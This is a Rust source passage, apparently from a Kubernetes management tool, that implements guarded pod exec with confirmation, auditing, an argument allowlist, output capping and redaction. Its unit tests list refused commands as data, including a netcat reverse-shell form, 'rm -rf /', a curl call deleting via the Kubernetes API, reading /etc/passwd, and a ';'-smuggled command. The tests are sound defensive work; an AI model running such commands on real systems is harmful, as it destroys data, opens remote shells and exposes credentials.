async fn read_capped(mut r: impl tokio::io::AsyncRead + Unpin, buf: &mut Vec<u8>) {
    let mut chunk = [0u8; 8192];
    loop {
        match r.read(&mut chunk).await {
            Ok(0) | Err(_) => return,
            Ok(n) => {
                if buf.len() < EXEC_OUTPUT_BYTES {
                    let room = EXEC_OUTPUT_BYTES - buf.len();
                    buf.extend_from_slice(&chunk[..n.min(room)]);
                }
            }
        }
    }
}

impl Core {
    pub async fn pod_exec_plan(&self, p: &ExecIn) -> Result<Plan, CoreError> {
        let r = self.pod_exec_plan_inner(p).await;
        self.plan_failed(
            "pod_exec",
            p.context.as_deref(),
            (p.namespace.as_deref(), "Pod", &p.name),
            r,
        )
        .await
    }

    async fn pod_exec_plan_inner(&self, p: &ExecIn) -> Result<Plan, CoreError> {
        self.guard.check_any_tier(Tier::Danger)?;
        self.guard.check_sensitive(Sensitive::Secrets)?;
        validate_argv(&p.argv)?;
        let (_, _, plan) = self
            .danger_base(
                "exec",
                p.context.as_deref(),
                p.namespace.as_deref(),
                Some("v1"),
                "Pod",
                &p.name,
                (p.expected_uid.as_deref(), None),
            )
            .await?;
        let secs = p
            .timeout_seconds
            .unwrap_or(EXEC_DEFAULT_SECS)
            .clamp(1, EXEC_MAX_SECS);
        Ok(plan
            .with_params(json!({"argv": p.argv, "container": p.container, "timeout_seconds": secs}))
            .with_warning("the command runs inside the container and can read its environment, files and secrets"))
    }

    pub async fn pod_exec(&self, c: Confirmed<Plan>) -> Result<ExecOut, CoreError> {
        self.audit_started("pod_exec", &c);
        let r = self.pod_exec_run(&c).await;
        self.finish(
            "pod_exec",
            &c,
            r,
            |o| json!({"argv": o.argv, "exit_code": o.exit_code, "timed_out": o.timed_out}),
        )
        .await
    }

    async fn pod_exec_run(&self, c: &Confirmed<Plan>) -> Result<ExecOut, CoreError> {
        let plan = c.plan();
        self.guard.check_sensitive(Sensitive::Secrets)?;
        let argv: Vec<String> = plan.params["argv"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|a| a.as_str().map(str::to_owned))
            .collect();
        validate_argv(&argv)?;
        // A pod's resourceVersion moves with every status update, so only the uid is bound.
        let (t, _) = self.reconfirm(c, false).await?;
        let secs = plan.params["timeout_seconds"]
            .as_u64()
            .unwrap_or(EXEC_DEFAULT_SECS);
        let ns = t.namespace_str().unwrap_or_default();
        let pods: Api<Pod> = Api::namespaced(t.conn.stream_client()?, ns);
        let mut ap = kube::api::AttachParams::default()
            .stdin(false)
            .stdout(true)
            .stderr(true)
            .tty(false);
        if let Some(cn) = plan.params["container"].as_str() {
            ap = ap.container(cn);
        }
        let mut proc = pods
            .exec(&plan.name, argv.clone(), &ap)
            .await
            .map_err(|e| CoreError::from_kube(e, &t.label()))?;
        let (mut out, mut err) = (Vec::new(), Vec::new());
        let (so, se) = (proc.stdout(), proc.stderr());
        let status = proc.take_status();
        let run = async {
            let reads = async {
                tokio::join!(
                    async {
                        if let Some(r) = so {
                            read_capped(r, &mut out).await;
                        }
                    },
                    async {
                        if let Some(r) = se {
                            read_capped(r, &mut err).await;
                        }
                    }
                );
            };
            reads.await;
            match status {
                Some(s) => s.await,
                None => None,
            }
        };
        let (code, timed_out) = match tokio::time::timeout(Duration::from_secs(secs), run).await {
            Ok(s) => (s.as_ref().and_then(exit_code), false),
            Err(_) => (None, true),
        };
        drop(proc);
        let mut truncated = out.len() >= EXEC_OUTPUT_BYTES || err.len() >= EXEC_OUTPUT_BYTES;
        // One budget for both streams: each gets half of what KUBERNETES_MAX_OUTPUT leaves after the envelopes.
        let half = exec_stream_budget(self.cfg.max_output);
        let mut wrap = |what: &str, b: &[u8]| {
            let text = self.redactor.text(&String::from_utf8_lossy(b));
            let capped = crate::text::cap(&text, half, Some("run a narrower command"));
            truncated |= capped.truncated;
            untrusted(
                &format!("pod_exec {what} {}/{}", ns, plan.name),
                &capped.text,
            )
        };
        let stdout = wrap("stdout", &out);
        let stderr = wrap("stderr", &err);
        Ok(ExecOut {
            context: plan.context.clone(),
            namespace: plan.namespace.clone(),
            pod: plan.name.clone(),
            argv,
            exit_code: code,
            timed_out,
            stdout,
            stderr,
            truncated,
            plan_hash: plan.hash(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn v(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn allowlisted_binaries_pass() {
        assert!(validate_argv(&v(&["ls", "-la", "/etc"])).is_ok());
        assert!(validate_argv(&v(&["env"])).is_ok());
        assert!(validate_argv(&v(&["printenv"])).is_ok());
        assert!(validate_argv(&v(&["tail", "-n", "50", "/var/log/app.log"])).is_ok());
        assert!(validate_argv(&v(&["ping", "-c", "3", "api"])).is_ok());
        assert!(validate_argv(&v(&["nslookup", "api.shop.svc"])).is_ok());
        assert!(validate_argv(&v(&["ps", "aux"])).is_ok());
    }

    #[test]
    fn shells_paths_and_joined_strings_are_refused() {
        for bad in [
            v(&["sh", "-c", "id"]),
            v(&["bash"]),
            v(&["/bin/sh", "-c", "id"]),
            v(&["ls -la /etc"]),
            v(&["ls; id"]),
            v(&["/bin/ls"]),
            v(&["python3", "-c", "1"]),
            v(&["rm", "-rf", "/"]),
        ] {
            assert!(
                validate_argv(&bad).unwrap_err().is(Code::PolicyDenied),
                "{bad:?}"
            );
        }
        assert!(validate_argv(&[]).unwrap_err().is(Code::InvalidArgument));
    }

    #[test]
    fn network_clients_are_gone_and_flags_are_a_closed_set() {
        for bad in [
            // removed binaries: they write files or call the API server with the pod token
            v(&["curl", "-s", "http://a"]),
            v(&["curl", "-sSo", "/tmp/x", "http://a"]),
            v(&["curl", "-X", "DELETE", "https://kubernetes.default/api"]),
            v(&["wget", "http://a"]),
            v(&["nc", "-e", "/bin/sh", "host", "1"]),
            // env and printenv take no arguments at all
            v(&["env", "sh"]),
            v(&["env", "-i"]),
            v(&["printenv", "HOME"]),
            // unlisted flags, long forms with =, clusters, a bare dash
            v(&["ls", "--color=always"]),
            v(&["ls", "-laZ"]),
            v(&["ls", "-"]),
            v(&["cat", "-n", "/etc/hosts"]),
            v(&["tail", "-f", "/var/log/x"]),
            v(&["tail", "-n"]),
            v(&["tail", "-n", "5x", "f"]),
            v(&["dig", "-f", "/etc/passwd"]),
            v(&["ping", "-f", "host"]),
            // positional arguments where the binary can change state
            v(&["hostname", "evil"]),
            v(&["date", "010100002030"]),
            v(&["date", "-s", "x"]),
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn non_ascii_argv_is_refused_without_a_panic() {
        // a byte slice such as `&a[..2]` on these would split a character
        assert!(validate_argv(&v(&["ls", "-\u{e9}x"])).is_err());
        assert!(validate_argv(&v(&["\u{e9}\u{e9}"])).is_err());
        assert!(validate_argv(&v(&["cat", "/tmp/\u{e9}\u{e9}"])).is_ok());
    }

    #[test]
    fn exec_streams_share_one_budget() {
        assert!(2 * exec_stream_budget(32_000) + 800 <= 32_000);
        assert_eq!(exec_stream_budget(100), 0);
    }

    #[test]
    fn pods_that_must_stay_are_skipped() {
        let pod = |owner: Option<&str>, mirror: bool, phase: &str| -> Pod {
            serde_json::from_value(json!({
                "metadata": {"name": "p",
                    "ownerReferences": owner.map(|k| vec![json!({"apiVersion": "apps/v1", "kind": k, "name": "o", "uid": "u"})]),
                    "annotations": mirror.then(|| json!({"kubernetes.io/config.mirror": "x"}))},
                "status": {"phase": phase}
            }))
            .unwrap()
        };
        assert_eq!(
            pod_skip_reason(&pod(Some("DaemonSet"), false, "Running")),
            Some("owned by a DaemonSet")
        );
        assert_eq!(
            pod_skip_reason(&pod(None, true, "Running")),
            Some("mirror pod")
        );
        assert_eq!(
            pod_skip_reason(&pod(None, false, "Succeeded")),
            Some("already terminated")
        );
        assert_eq!(
            pod_skip_reason(&pod(Some("ReplicaSet"), false, "Running")),
            None
        );
    }

    #[test]
    fn exit_codes_come_from_the_status() {
        let ok: k8s_openapi::apimachinery::pkg::apis::meta::v1::Status =
            serde_json::from_value(json!({"status": "Success"})).unwrap();
        assert_eq!(exit_code(&ok), Some(0));
        let fail: k8s_openapi::apimachinery::pkg::apis::meta::v1::Status =
            serde_json::from_value(json!({
            "status": "Failure", "details": {"causes": [{"reason": "ExitCode", "message": "3"}]}}))
            .unwrap();
        assert_eq!(exit_code(&fail), Some(3));
    }
}
